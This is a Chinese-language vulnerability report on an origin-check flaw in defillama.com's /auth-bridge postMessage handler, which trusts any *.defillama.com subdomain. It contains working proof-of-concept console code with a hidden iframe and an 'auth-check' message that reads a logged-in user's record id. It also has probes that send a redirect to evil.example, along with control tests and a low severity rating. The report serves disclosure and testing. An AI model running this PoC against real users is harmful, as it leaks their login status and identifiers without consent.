# defillama.com /auth-bridge：postMessage 认证桥只校验 *.defillama.com

## 漏洞本质
主站 `/auth-bridge` 页面注册一个 postMessage provider，供 investors / enterprise 等子站查询「当前用户是否已登录主站」。
它的 origin 校验是：

```js
let O = new Set(["https://investors.defillama.com"]);
function _(e){
  if (!(O.has(e.origin) ||
        (t = new URL(e.origin), t.protocol === "https:" &&
         t.hostname !== "defillama.com" && t.hostname.endsWith(".defillama.com")))
      || e.data?.type !== "auth-check") return;
  // ...
  r = t?.token ? { id: t.record?.id ?? null } : null;
  // e.source.postMessage(r, { targetOrigin: e.origin })
}
```

也就是：**任何 https 且 hostname 以 `.defillama.com` 结尾的 origin 都被信任**。
只要求「有子域脚本执行」→ 就能跨域读到主站登录态与 PocketBase 用户 record id。
回包**不含 token**，provider 也不接受写态/登出/跳转 → 影响上限是信息泄露，不是会话劫持。

## 前置条件
1. 受害者在 `https://defillama.com` 已登录：`localStorage.pocketbase_auth = {token, record:{id, email, ...}}`。
2. 验证者能在任一 `https://*.defillama.com` 子域执行脚本（子域 XSS / 内容注入 / 静态站点或子域接管）。
3. 浏览器环境。headless Chromium 直接访问常被 Cloudflare challenge 拦住导致 iframe 不加载；
   用已过挑战的真实会话 / 有头浏览器 / Playwright 复用生产 cookie 上下文。

## 定位 handler（先确认目标没改版）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" https://defillama.com/ -o home.html
grep -oE '/_next/static/chunks/[A-Za-z0-9_-]+\.js' home.html | sort -u > chunks.txt
while read -r c; do
  curl -sS -k --noproxy '*' -A "$UA" "https://defillama.com$c" \
   | grep -q 'auth-check' && echo "HIT $c"
done < chunks.txt
# 命中 chunk 后再 grep： bridge-ready / auth-response / endsWith(".defillama.com") / investors.defillama.com
```
判定仍存在的三个字符串特征：`new Set(["https://investors.defillama.com"])`、`endsWith(".defillama.com")`、`"auth-check"`。

## 复现步骤（在任意 https://*.defillama.com 页面的控制台执行）

### 步骤 1 — 挂载 iframe 并等待 bridge-ready
```js
const f = document.createElement('iframe');
f.src = 'https://defillama.com/auth-bridge';
f.style.display = 'none';
document.body.appendChild(f);
window.addEventListener('message', e => console.log(e.origin, JSON.stringify(e.data)));
// 期望: https://defillama.com {"type":"bridge-ready"}
```
`bridge-ready` 由 provider 以 `targetOrigin='*'` 广播；它只证明 iframe 已加载并注册监听器，**不能作为漏洞证据**。

### 步骤 2 — 发起 auth-check（核心判据）
```js
f.contentWindow.postMessage({type:'auth-check'}, 'https://defillama.com');
// 已登录期望: {"origin":"https://defillama.com",
//              "data":{"type":"auth-response","user":{"id":"<pocketbase record id>"}}}
// 未登录期望: {"type":"auth-response","user":null}
```
要额外区分「未登录」与「被拒」，用下面两组对照。

### 步骤 3 — 对照组（必做）
```js
// A) 未登录态：在 defillama.com 页面清 localStorage 后重发
//    → auth-response 里 user: null（说明桥是通的，只是没会话）
// B) 非白名单 origin：把同一段 JS 放到 http://127.0.0.1:18119/evil.html 执行
//    → 只收到 {"type":"bridge-ready"}，发 auth-check 后无 auth-response
```

### 步骤 4 — 副作用/定级对照（证明不能升级）
```js
f.contentWindow.postMessage({type:'set-auth', user:{id:'attacker'}, token:'x'}, 'https://defillama.com');
f.contentWindow.postMessage({type:'login'},  'https://defillama.com');
f.contentWindow.postMessage({type:'logout'}, 'https://defillama.com');
f.contentWindow.postMessage({type:'redirect', url:'https://evil.example/'}, 'https://defillama.com');
// 实测：18 次全部零回包；provider 页 localStorage 与 location.href 均不变
```

## 判据（全中才算成立）
1. 非白名单 origin（如 127.0.0.1）只拿到 `bridge-ready`，无 `auth-response` → origin 校验存在。
2. `https://<任意子域>.defillama.com` 页面拿到带 `user.id` 的 `auth-response` → 信任面被通配放宽。
3. 清 localStorage 后同调用回 `user:null` → 差异来自会话，不是缓存/伪造回包。
4. 侧效应消息零回包、provider 页面状态不变 → 只能读，不能写。

## 常见失败原因
- **iframe 还没加载完就 postMessage**：必须先等到 `bridge-ready`（或轮询 `f.contentWindow` / 等 2–3s）。
- **sender 用 http 或 IP**：`http://` 时 protocol 断言直接失败；IP/localhost 不在 `*.defillama.com`，必然只有 bridge-ready。
- **子域是 `defillama.com` 本身**：代码里显式 `t.hostname !== "defillama.com"`，apex 反而不算白名单（但 apex 与主站同源，本就不需要这个桥）。
- **headless 被 Cloudflare 挑战**：iframe 报 challenge 页，永远等不到 bridge-ready；改用已过挑战的浏览器上下文。
- **chunk 哈希变化**：文件名会轮换，必须重新从首页 HTML 抽取，不要硬编码。
- 系统代理会改写/拦截 iframe 侧流量时，同样表现为只拿到 bridge-ready，先排除代理。

## 影响上限（定级口径）
- 泄露：受害者是否登录 defillama.com + PocketBase `record.id`（及由此可关联的公开 profile）。
- **不泄露** token、邮箱等会话凭据；不能写登录态、不能登出、不能开放重定向。
- 需先有 `*.defillama.com` 子域脚本执行这一前置 → 定 **low**，作为子域 XSS/接管链的「放大器」而不是独立入口。